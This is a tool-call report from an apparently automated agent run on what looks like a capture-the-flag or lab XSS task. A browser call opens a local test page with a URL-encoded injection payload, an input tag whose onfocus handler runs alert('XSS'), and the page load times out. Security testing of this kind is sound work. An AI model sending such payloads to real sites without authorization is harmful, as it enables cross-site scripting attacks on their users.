# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-4-1
- **Identifier**: browser_open_autofocus_payload
- **Call ID**: 3Ick3uYTTC3VPu0u5Hkz9b8LMo4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32778/page?name=%3Cinput%20autofocus%20onfocus%3Dalert(%22XSS%22)%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32778/page?name=%3Cinput%20autofocus%20onfocus%3Dalert(%22XSS%22)%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
